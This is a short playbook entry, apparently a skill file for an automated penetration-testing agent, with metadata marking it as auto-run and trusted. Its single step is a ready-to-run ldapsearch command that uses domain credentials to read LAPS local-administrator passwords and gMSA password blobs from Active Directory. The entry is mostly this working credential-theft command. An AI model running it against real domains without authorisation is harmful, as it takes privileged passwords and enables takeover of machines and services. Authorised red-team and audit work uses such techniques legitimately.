---
id: gap-active-directory-gmsa-laps
name: gMSA and LAPS
description: Enumerate gMSA and LAPS password readers and recover readable secrets.
category: active-directory
triggers: [gmsa, laps, ms-mcs-admpwd, managed service account]
tools: [ldapsearch, bloodhound-python]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 84
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [active-directory-category-overview, gap-active-directory-dcsync]
references: [skill:active-directory-category-overview, skill:gap-active-directory-dcsync]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# gMSA / LAPS

Requires domain credentials.

## Steps

### 1. Query gMSA/LAPS attributes

```bash
: "${AD_DOMAIN:?set AD_DOMAIN}" "${AD_USER:?set AD_USER}" "${AD_PASS:?set AD_PASS}"
BASE="DC=$(echo "$AD_DOMAIN" | sed 's/\./,DC=/g')"
ldapsearch -x -H "ldap://{target}" -D "$AD_USER@$AD_DOMAIN" -w "$AD_PASS" -b "$BASE" \
  "(|(objectClass=msDS-GroupManagedServiceAccount)(ms-Mcs-AdmPwd=*))" \
  sAMAccountName ms-Mcs-AdmPwd msDS-ManagedPassword 2>/dev/null | head -120
```

## Expected

A readable LAPS password or gMSA blob.
